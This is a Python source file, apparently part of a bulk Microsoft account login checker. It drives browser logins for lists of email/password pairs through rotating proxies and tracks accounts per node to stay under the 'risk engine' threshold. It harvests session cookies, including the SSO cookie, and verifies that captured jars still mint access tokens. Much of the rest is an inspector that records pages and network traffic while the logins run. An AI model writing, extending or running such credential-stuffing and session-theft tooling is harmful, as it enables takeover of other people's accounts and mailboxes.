    t("STEP", "run start: %d account(s), %d worker(s), %d proxy line(s), mode=%s, "
              "sticky=%s, warm=%s, human=%s, transport tries=%d, inspect=%s"
      % (total, min(workers, total), len(pool), mode, sticky, warm, human, tries,
         "on" if cfg else "off"))
    per = accounts_per_proxy(total, pool)
    if per > ACCOUNTS_PER_PROXY_WARN:
        t("WARN", "%.1f account(s) per node in one run - above %d the risk "
                  "engine starts asking for a code"
          % (per, ACCOUNTS_PER_PROXY_WARN))

    def _proxy_for(index, attempt=1):
        """A node for this account. Sticky pins it; a retry steps off it."""
        if not pool:
            return None
        if sticky:
            return pool[(index + attempt - 1) % len(pool)]
        with lock:
            cursor[0] = (cursor[0] + 1) % len(pool)
            return pool[cursor[0]]

    def _take():
        with lock:
            if nxt[0] >= total:
                return None
            i = nxt[0]
            nxt[0] = i + 1
            return i

    def _note(email, msg, shot):
        if callable(inspect_note):
            try:
                inspect_note(email, msg, shot)
            except Exception:
                pass

    def _blank(i, detail):
        return {"email": accounts[i][0], "password": accounts[i][1],
                "status": "error", "detail": detail, "cookies": [],
                "storage_state": None, "files": {}, "inspect": "", "node": ""}

    def _fire_result(row):
        if not callable(on_result):
            return
        try:
            on_result(row.get("email"), row.get("status"),
                      row.get("detail"), row.get("node") or "",
                      row.get("inspect") or "")
        except TypeError:
            try:
                on_result(row.get("email"), row.get("status"),
                          row.get("detail"), row.get("node") or "")
            except Exception:
                pass
        except Exception:
            pass

    def _run_account(pw, i):
        email, password = accounts[i]
        row = {"email": email, "password": password, "status": "error",
               "detail": "", "cookies": [], "storage_state": None, "files": {},
               "inspect": "", "node": ""}
        rec = None
        if cfg and (cfg["only"] is None or email.lower() in cfg["only"]):
            folder = os.path.join(cfg["root"] or (out_dir or "ms_cookies"),
                                  _slug(email))
            rec = _Recorder(folder, email, capture=cfg["capture"],
                            shot_statuses=cfg["shot_statuses"],
                            max_shots=cfg["max_shots"])
            row["inspect"] = folder
            t("STEP", "inspect bundle: %s" % folder, email)
        if rec is not None:
            _REC.rec = rec
            rec.note_cb = _note
        started = time.time()
        try:
            for n in range(1, tries + 1):
                if stop is not None and stop.is_set():
                    t("WARN", "stop honoured before account %d" % (i + 1), email)
                    break
                line = _proxy_for(i, n)
                row["node"] = line or "direct"
                suffix = "" if n == 1 else " transport retry %d" % (n - 1)
                t("STEP", "--- account %d/%d%s ---" % (i + 1, total, suffix), email)
                t("STEP", "node: %s" % (line or "direct"), email)
                browser = None
                ctx = None
                try:
                    browser = _launch(pw, parse_proxy(line) if line else None)
                    ctx = _context(browser, mode)
                    # A retry must change a condition, and here the condition
                    # most likely to be at fault IS the warm profile: a stale
                    # __Host-MSAAUTHP or amsc is what paints the login page blank
                    # and what pushes it onto the recovery shell. Attempt 1
                    # keeps it, a retry goes cold.
                    if warm and n == 1:
                        prior = load_state(email, out_dir)
                        if prior:
                            try:
                                _prior = prior.get("cookies") or []
                                ctx.add_cookies(_prior)
                                t("STEP", "warm profile loaded: %d cookie(s)%s"
                                  % (len(_prior),
                                     ", SSO token present"
                                     if any(c.get("name") == "__Host-MSAAUTHP"
                                            for c in _prior) else ""), email)
                            except Exception:
                                t("WARN", "warm profile rejected", email)
                    elif warm:
                        t("STEP", "transport retry - starting cold, no warm "
                                  "profile", email)
                    page = ctx.new_page()
                    if rec is not None:
                        rec.attach(page)
                    status, detail = login(
                        page, email, password, mode,
                        lambda lv, m, w=email: t(lv, m, w), email, human=human)
                    row["status"], row["detail"] = status, detail
                    if status in CAPTURE_STATUSES:
                        _take_session(row, ctx, email, out_dir,
                                      lambda lv, m, w=email: t(lv, m, w))
                        if status != "valid":
                            t("OK", "session kept despite %s - the jar is still "
                                    "worth having" % status, email)
                except Exception as exc:
                    row["status"] = "error"
                    row["detail"] = "%s: %s" % (type(exc).__name__, exc)
                    t("BAD", "raised: %s" % row["detail"], email)
                finally:
                    try:
                        if ctx is not None:
                            ctx.close()
                    except Exception:
                        pass
                    try:
                        if browser is not None:
                            browser.close()
                    except Exception:
                        pass
                if row["status"] != "error" or n >= tries:
                    break
                t("WARN", "transport failure - stepping to another node", email)
        finally:
            if rec is not None:
                if stop is not None and stop.is_set():
                    rec.note("partial", "the run was stopped during this account")
                _REC.rec = None
                try:
                    rec.write_all(row["status"], row["detail"])
                except Exception:
                    pass
                row["shots"] = rec.shots
                row["captured"] = rec.shot_taken
                row["console"] = len(rec.console)
                row["network"] = len(rec.network)
                t("STEP", "inspect kept %d of %d shot(s)" % (rec.shots,
                                                            rec.shot_taken), email)
        t("STEP", "account %d done: %s in %.1fs"
          % (i + 1, row["status"], time.time() - started), email)
        _fire_result(row)
        return row

    def _work():
        t("STEP", "worker up")
        try:
            with sync_playwright() as pw:
                while True:
                    if stop is not None and stop.is_set():
                        t("WARN", "stop honoured")
                        break
                    i = _take()
                    if i is None:
                        break
                    try:
                        row = _run_account(pw, i)
                    except Exception as exc:
                        row = _blank(i, "worker step died: %s: %s"
                                     % (type(exc).__name__, exc))
                        t("BAD", row["detail"], row["email"])
                        _fire_result(row)
                    with lock:
                        results[i] = row
                        done[0] += 1
                        n = done[0]
                    if callable(progress):
                        try:
                            progress(n, total, row["email"], row["status"])
                        except Exception:
                            pass
        except Exception as exc:
            t("BAD", "worker died: %s: %s" % (type(exc).__name__, exc))

    threads = []
    for _w in range(min(workers, total)):
        th = threading.Thread(target=_work, daemon=True)
        th.start()
        threads.append(th)
    for th in threads:
        th.join()

    # A worker that died before the queue emptied must not leave holes.
    for i in range(total):
        if results[i] is None:
            results[i] = _blank(i, "worker did not finish this account")
            done[0] += 1

    t("STEP", "run end: %d result(s)" % len([r for r in results if r]))
    return [r for r in results if r]


def test_session(storage_state, mode="block", trace=None):
    if sync_playwright is None:
        return False, "playwright is not installed"
    cookies = (storage_state or {}).get("cookies") or []
    if not cookies:
        return False, "that file carries no cookies"

    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    t("STEP", "%d cookie(s) loaded" % len(cookies))
    try:
        with sync_playwright() as pw:
            browser = _launch(pw)
            ctx = _context(browser, mode)
            try:
                ctx.add_cookies(cookies)
                page = ctx.new_page()
                return _confirm_mailbox(page, t, 25)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        return False, "%s: %s" % (type(exc).__name__, exc)


def test_sso(storage_state, trace=None):
    """End-to-end SSO check. (True, '#access_token...') or (False, reason).

    `prompt=none` mints a token only if the jar is live the whole way. An
    #access_token fragment means it is; #error=login_required means the
    __Host- cookie did not land.
    """
    if sync_playwright is None:
        return False, "playwright is not installed"
    cookies = (storage_state or {}).get("cookies") or []
    if not cookies:
        return False, "that file carries no cookies"
    if not any(c.get("name") == "__Host-MSAAUTHP" for c in cookies):
        return False, "no __Host-MSAAUTHP in the file - the SSO token is missing"

    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    t("STEP", "%d cookie(s) loaded, SSO token present" % len(cookies))
    try:
        with sync_playwright() as pw:
            browser = _launch(pw)
            ctx = _context(browser, "block")
            try:
                ctx.add_cookies(cookies)
                page = ctx.new_page()
                try:
                    page.goto(MS_SSO_URL, wait_until="commit", timeout=30000)
                except Exception as exc:
                    t("WARN", "goto raised (%s) - reading the URL anyway"
                      % type(exc).__name__)
                end = time.time() + 15.0
                while time.time() < end:
                    url = page.url or ""
                    if "#access_token=" in url:
                        t("OK", "SSO minted a token")
                        return True, "access_token issued - the jar is live"
                    if "#error=" in url:
                        frag = url.split("#", 1)[-1][:120]
                        t("BAD", "SSO refused: %s" % frag)
                        return False, "refused (%s)" % frag
                    time.sleep(0.4)
                t("WARN", "SSO never answered, ended on %s" % (page.url or "?"))
                return False, "no fragment came back - ended on %s" % (page.url or "?")
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        return False, "%s: %s" % (type(exc).__name__, exc)


# ----------------------------------------------------------------- inspector
_REC = threading.local()

_BUNDLE_README = """ms_web inspector bundle
=======================
summary.json      what ran, what it decided, every checkpoint, click result
notes.log         every trace line, timestamped
console.jsonl     console messages and page errors      (if selected)
network.jsonl     requests and responses, in order      (if selected)
elements_NN_*.html  DOM snapshot at that checkpoint     (if selected)
clickmap_NN_*.json  every visible control: index, text, CSS path, box
shot_NN_*.png     viewport screenshot with the click map drawn on it
sources.json      script / stylesheet / iframe inventory
resources.json    resource timings, storage keys, cookie names

Screenshots are kept only for the statuses selected in the UI.
A requested stream that stayed empty carries a '#' header line, so empty and
not-requested are different things in the files.
"""

_JS_MAP = r"""
() => {
  const vis = (el) => {
    try {
      const r = el.getBoundingClientRect();
      if (r.width < 3 || r.height < 3) return false;
      const s = window.getComputedStyle(el);
      if (s.visibility === 'hidden' || s.display === 'none') return false;
      if (s.opacity === '0') return false;
      return r.bottom > 0 && r.top < window.innerHeight + 40;
    } catch (e) { return false; }
  };
  const esc = (v) => String(v).replace(/"/g, '\\"');
  const sel = (el) => {
    if (el.id && /^[A-Za-z][\w:.\-]*$/.test(el.id)) return '#' + el.id;
    const dt = el.getAttribute('data-testid');
    if (dt) return '[data-testid="' + esc(dt) + '"]';
    const nm = el.getAttribute('name');
    if (nm) return el.tagName.toLowerCase() + '[name="' + esc(nm) + '"]';
    const al = el.getAttribute('aria-label');
    if (al) return el.tagName.toLowerCase() + '[aria-label="' + esc(al) + '"]';
    let path = [], cur = el, depth = 0;
    while (cur && cur.nodeType === 1 && depth < 6) {
      let part = cur.tagName.toLowerCase();
      const p = cur.parentElement;
      if (p) {
        const same = Array.prototype.filter.call(p.children,
          (c) => c.tagName === cur.tagName);
        if (same.length > 1) part += ':nth-of-type(' + (same.indexOf(cur) + 1) + ')';
      }
      path.unshift(part);
      cur = p;
      depth += 1;
    }
    return path.join(' > ');
  };
  const nodes = document.querySelectorAll(
    'button, a[href], input, select, textarea, [role="button"], [role="link"],' +
    ' [role="checkbox"], summary, label');
  const out = [];
  let i = 0;
  for (const el of nodes) {
    if (!vis(el)) continue;
    const r = el.getBoundingClientRect();
    const text = (el.innerText || el.value || el.getAttribute('aria-label') ||
                  el.getAttribute('placeholder') || '').trim().slice(0, 90);
    out.push({i: i, tag: el.tagName.toLowerCase(), text: text,
              selector: sel(el), x: Math.round(r.left), y: Math.round(r.top),
              w: Math.round(r.width), h: Math.round(r.height),
              enabled: !el.disabled, role: el.getAttribute('role') || ''});
    i += 1;
    if (i >= 300) break;
  }
  return out;
}
"""

_JS_OVERLAY_ADD = r"""
(rows) => {
  const old = document.getElementById('__insp_overlay');
  if (old) old.remove();
  const host = document.createElement('div');
  host.id = '__insp_overlay';
  host.style.cssText =
    'position:fixed;left:0;top:0;width:100%;height:100%;pointer-events:none;' +
    'z-index:2147483647';
  for (const b of rows) {
    const d = document.createElement('div');
    d.style.cssText = 'position:absolute;left:' + b.x + 'px;top:' + b.y +
      'px;width:' + b.w + 'px;height:' + b.h +
      'px;border:2px solid #ff2d55;background:rgba(255,45,85,.12)';
    const t = document.createElement('span');
    t.textContent = b.i;
    t.style.cssText =
      'position:absolute;left:0;top:-16px;background:#ff2d55;color:#fff;' +
      'font:11px/16px monospace;padding:0 4px;border-radius:3px';
    d.appendChild(t);
    host.appendChild(d);
  }
  document.body.appendChild(host);
}
"""

_JS_OVERLAY_DEL = r"""
() => { const h = document.getElementById('__insp_overlay'); if (h) h.remove(); }
"""

_JS_SOURCES = r"""
() => ({
  origin: location.origin,
  title: document.title,
  scripts: Array.prototype.slice.call(document.scripts).map((s) => ({
    src: s.src || '', inline: !s.src, chars: (s.text || '').length })).slice(0, 200),
  styles: Array.prototype.slice.call(
    document.querySelectorAll('link[rel=stylesheet]')).map((l) => l.href).slice(0, 100),
  frames: Array.prototype.slice.call(
    document.querySelectorAll('iframe')).map((f) => f.src).slice(0, 50)
})
"""

_JS_RESOURCES = r"""
() => {
  const rows = performance.getEntriesByType('resource').map((e) => ({
    name: e.name, type: e.initiatorType, ms: Math.round(e.duration),
    size: e.transferSize }));
  const keys = (s) => { try { return Object.keys(s).slice(0, 200); }
                        catch (e) { return []; } };
  let cookieNames = [];
  try {
    cookieNames = document.cookie.split(';').map((c) => c.trim().split('=')[0])
      .filter(Boolean).slice(0, 200);
  } catch (e) {}
  return { resources: rows.slice(0, 500), localStorage: keys(localStorage),
           sessionStorage: keys(sessionStorage), cookieNames: cookieNames,
           origin: location.origin };
}
"""


class _Recorder:
    """One account's inspector capture. Every method is defensive."""

    MAX_CONSOLE = 2000
    MAX_NET = 3000
    MAX_NOTES = 6000
    MAX_HTML = 500000

    def __init__(self, folder, email, capture=DEFAULT_CAPTURES,
                 shot_statuses=DEFAULT_SHOT_STATUSES, max_shots=10):
        self.folder = folder
        self.email = email
        self.capture = set(capture or ()) & set(CAPTURES)
        self.shot_statuses = set(shot_statuses or ()) & set(STATUSES)
        self.max_shots = max(1, min(int(max_shots or 10), 24))
        self.seq = 0
        self.shots = 0
        self.shot_taken = 0
        self.console = []
        self.network = []
        self.notes = []
        self.checkpoints = []
        self.maps = {}
        self.pending_shots = []
        self.sources = None
        self.resources = None
        self.click_result = ""
        self.note_cb = None
        self.lock = threading.Lock()
        try:
            os.makedirs(folder, exist_ok=True)
        except Exception:
            pass

    def _stamp(self):
        self.seq += 1
        return "%02d" % self.seq

    def note(self, kind, text):
        with self.lock:
            if len(self.notes) < self.MAX_NOTES:
                self.notes.append("%s  [%s]  %s"
                                  % (datetime_stamp(), kind, text))
        cb = self.note_cb
        if callable(cb):
            try:
                cb(self.email, "%s: %s" % (kind, text), "")
            except Exception:
                pass

    def _on_console(self, msg):
        try:
            loc = msg.location if isinstance(msg.location, dict) else {}
            with self.lock:
                if len(self.console) >= self.MAX_CONSOLE:
                    return
                self.console.append({"t": datetime_stamp(), "type": msg.type,
                                     "text": msg.text,
                                     "url": loc.get("url", "")})
        except Exception:
            pass

    def _on_request(self, req):
        try:
            with self.lock:
                if len(self.network) >= self.MAX_NET:
                    return
                self.network.append({"t": datetime_stamp(), "kind": "request",
                                     "method": req.method, "url": req.url,
                                     "type": req.resource_type})
        except Exception:
            pass

    def _on_response(self, resp):
        try:
            with self.lock:
                if len(self.network) >= self.MAX_NET:
                    return
                self.network.append({"t": datetime_stamp(), "kind": "response",
                                     "status": resp.status, "url": resp.url})
        except Exception:
            pass

    def _on_failed(self, req):
        try:
            self.note("requestfailed", "%s %s" % (req.method, req.url))
        except Exception:
            pass

    def _on_nav(self, frame):
        try:
            if frame == frame.page.main_frame:
                self.note("nav", frame.url)
        except Exception:
            pass

    def attach(self, page):
        try:
            if "console" in self.capture:
                page.on("console", self._on_console)
                page.on("pageerror", lambda e: self.note("pageerror", str(e)))
                page.on("requestfailed", self._on_failed)
            if "network" in self.capture:
                page.on("request", self._on_request)
                page.on("response", self._on_response)
            page.on("framenavigated", self._on_nav)
        except Exception as exc:
            self.note("warn", "attach failed: %s" % exc)

    def _eval(self, page, js):
        try:
            return page.evaluate(js)
        except Exception as exc:
            self.note("warn", "eval failed: %s" % exc)
            return None

    def click_map(self, page):
        rows = self._eval(page, _JS_MAP)
        return rows if isinstance(rows, list) else []

    def shot(self, page, tag, rows):
        if not self.shot_statuses or self.shot_taken >= self.max_shots:
            return
        self.shot_taken += 1
        try:
            page.evaluate(_JS_OVERLAY_ADD, rows)
        except Exception:
            pass
        path = os.path.join(self.folder, "shot_%s.png" % tag)
        try:
            page.screenshot(path=path)
            with self.lock:
                self.pending_shots.append((tag, path))
        except Exception as exc:
            self.note("warn", "screenshot failed: %s" % exc)
        finally:
            try:
                page.evaluate(_JS_OVERLAY_DEL)
            except Exception:
                pass
        cb = self.note_cb
        if callable(cb):
            try:
                cb(self.email, "shot %s" % tag, path)
            except Exception:
                pass

    def checkpoint(self, page, label, shot=True, kind="normal"):
        tag = "%s_%s" % (self._stamp(), _slug(label)[:40])
        url = ""
        try:
            url = page.url
        except Exception:
            pass
        self.checkpoints.append({"tag": tag, "label": label, "url": url,
                                 "kind": kind})
        self.note("checkpoint", "%s %s" % (label, url))
        if "elements" in self.capture:
            html = ""
            try:
                html = page.evaluate("() => document.documentElement.outerHTML") or ""
            except Exception:
                pass
            if html:
                try:
                    with open(os.path.join(self.folder, "elements_%s.html" % tag),
                              "w", encoding="utf-8", errors="ignore") as fh:
                        fh.write(html[:self.MAX_HTML])
                except Exception:
                    pass
            rows = self.click_map(page)
            self.maps[tag] = rows
            try:
                with open(os.path.join(self.folder, "clickmap_%s.json" % tag),
                          "w", encoding="utf-8") as fh:
                    json.dump(rows, fh, indent=1)
            except Exception:
                pass
        else:
            rows = self.click_map(page)
        if "sources" in self.capture and self.sources is None:
            self.sources = self._eval(page, _JS_SOURCES)
        if "resources" in self.capture and self.resources is None:
            self.resources = self._eval(page, _JS_RESOURCES)
        if shot:
            self.shot(page, tag, rows)

    def click(self, page, target, t):
        target = (target or "").strip()
        if not target:
            return False, "no target"
        sel = target
        if target.isdigit():
            last = list(self.maps.values())[-1] if self.maps else []
            idx = int(target)
            hit = next((r for r in last if r.get("i") == idx), None)
            if hit is None:
                return False, "index %d is not in the last click map" % idx
            sel = hit.get("selector") or ""
            if not sel:
                return False, "that map row carries no selector"
        self.note("click", sel)
        try:
            page.locator(sel).first.click(timeout=8000)
        except Exception as exc:
            return False, "click failed on %s: %s" % (sel, type(exc).__name__)
        return True, "clicked %s" % sel

    def write_all(self, status, detail):
        keep = _map_status(status) in self.shot_statuses
        kept = 0
        for tag, path in self.pending_shots:
            if keep:
                kept += 1
                continue
            try:
                os.remove(path)
            except Exception:
                pass
        self.shots = kept

        def dump(name, obj):
            try:
                with open(os.path.join(self.folder, name), "w",
                          encoding="utf-8") as fh:
                    json.dump(obj, fh, indent=1)
            except Exception:
                pass

        def stream(name, rows, what):
            try:
                with open(os.path.join(self.folder, name), "w",
                          encoding="utf-8") as fh:
                    if not rows:
                        fh.write("# requested - no %s arrived\n" % what)
                        return
                    for row in rows:
                        fh.write(json.dumps(row) + "\n")
            except Exception:
                pass

        with self.lock:
            con = list(self.console)
            net = list(self.network)
            notes = list(self.notes)
        if "console" in self.capture:
            stream("console.jsonl", con, "console message")
        if "network" in self.capture:
            stream("network.jsonl", net, "request")
        try:
            with open(os.path.join(self.folder, "notes.log"), "w",
                      encoding="utf-8") as fh:
                fh.write("\n".join(notes) + "\n")
        except Exception:
            pass
        if "sources" in self.capture:
            dump("sources.json", self.sources or {})
        if "resources" in self.capture:
            dump("resources.json", self.resources or {})
        dump("summary.json", {"email": self.email, "status": status,
                              "detail": detail, "shots": kept,
                              "captured": self.shot_taken,
                              "capture": sorted(self.capture),
                              "shot_statuses": sorted(self.shot_statuses),
                              "checkpoints": self.checkpoints,
                              "click_result": self.click_result,
                              "console": len(con), "network": len(net)})
        try:
            with open(os.path.join(self.folder, "README.txt"), "w",
                      encoding="utf-8") as fh:
                fh.write(_BUNDLE_README)
        except Exception:
            pass


def _probe(page, label, kind="normal", shot=True):
    rec = getattr(_REC, "rec", None)
    if rec is None or page is None:
        return
    try:
        rec.checkpoint(page, label, shot=shot, kind=kind)
    except Exception:
        pass


def inspect_one(email, password, proxy=None, mode="block", out_dir=None,
                trace=None, click="", max_shots=10,
                capture=DEFAULT_CAPTURES, shot_statuses=DEFAULT_SHOT_STATUSES,
                human=True, warm=True):
    """One account with a full bundle. Returns a result dict. Never raises."""
    row = {"email": email, "status": "error", "detail": "", "dir": out_dir or "",
           "error": "", "shots": 0, "captured": 0, "console": 0, "network": 0,
           "clicked": ""}
    if sync_playwright is None:
        row["error"] = row["detail"] = "playwright is not installed"
        return row
    if not out_dir:
        row["error"] = row["detail"] = "no output folder was given"
        return row

    rec = _Recorder(out_dir, email, capture=capture,
                    shot_statuses=shot_statuses, max_shots=max_shots)

    def t(level, msg):
        rec.note(level, msg)
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    _REC.rec = rec
    conf = parse_proxy(proxy) if isinstance(proxy, str) else proxy
    try:
        with sync_playwright() as pw:
            browser = _launch(pw, conf)
            ctx = _context(browser, mode)
            try:
                if warm:
                    prior = load_state(email, out_dir)
                    if prior:
                        try:
                            ctx.add_cookies(prior.get("cookies") or [])
                        except Exception:
                            pass
                page = ctx.new_page()
                rec.attach(page)
                status, detail = login(page, email, password, mode, t,
                                       human=human)
                row["status"], row["detail"] = status, detail
                if click:
                    ok, why = rec.click(page, click, t)
                    row["clicked"] = why
                    t("STEP", "click %r -> %s" % (click, why))
                    if ok:
                        time.sleep(2.5)
                        _probe(page, "after-click", kind="signal", shot=True)
                        ok2, why2 = _confirm_mailbox(page, t)
                        t("STEP", "mailbox after the click: %s (%s)" % (ok2, why2))
                        row["clicked"] += " | mailbox after: %s" % why2
                if status in CAPTURE_STATUSES:
                    row["cookies"] = ctx.cookies()
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        row["error"] = row["detail"] = "%s: %s" % (type(exc).__name__, exc)
    finally:
        _REC.rec = None
        rec.click_result = row["clicked"]
        try:
            rec.write_all(row["status"], row["detail"])
        except Exception:
            pass
        row["shots"] = rec.shots
        row["captured"] = rec.shot_taken
        row["console"] = len(rec.console)
        row["network"] = len(rec.network)
    return row


def zip_bundle(folder, limit_mb=40):
    if not folder or not os.path.isdir(folder):
        return b"", "no bundle folder"
    buf = io.BytesIO()
    total = 0
    budget = float(limit_mb) * 1024.0 * 1024.0
    try:
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for name in sorted(os.listdir(folder)):
                path = os.path.join(folder, name)
                if not os.path.isfile(path):
                    continue
                size = os.path.getsize(path)
                if total + size > budget:
                    continue
                total += size
                zf.write(path, name)
    except Exception as exc:
        return b"", "%s: %s" % (type(exc).__name__, exc)
    return buf.getvalue(), "%d bytes" % total


def list_bundles(root, limit=60):
    if not root or not os.path.isdir(root):
        return []
    rows = []
    for name in os.listdir(root):
        path = os.path.join(root, name)
        if os.path.isdir(path):
            try:
                rows.append((os.path.getmtime(path), path))
            except Exception:
                continue
    rows.sort(reverse=True)
    return [p for _m, p in rows[:limit]]
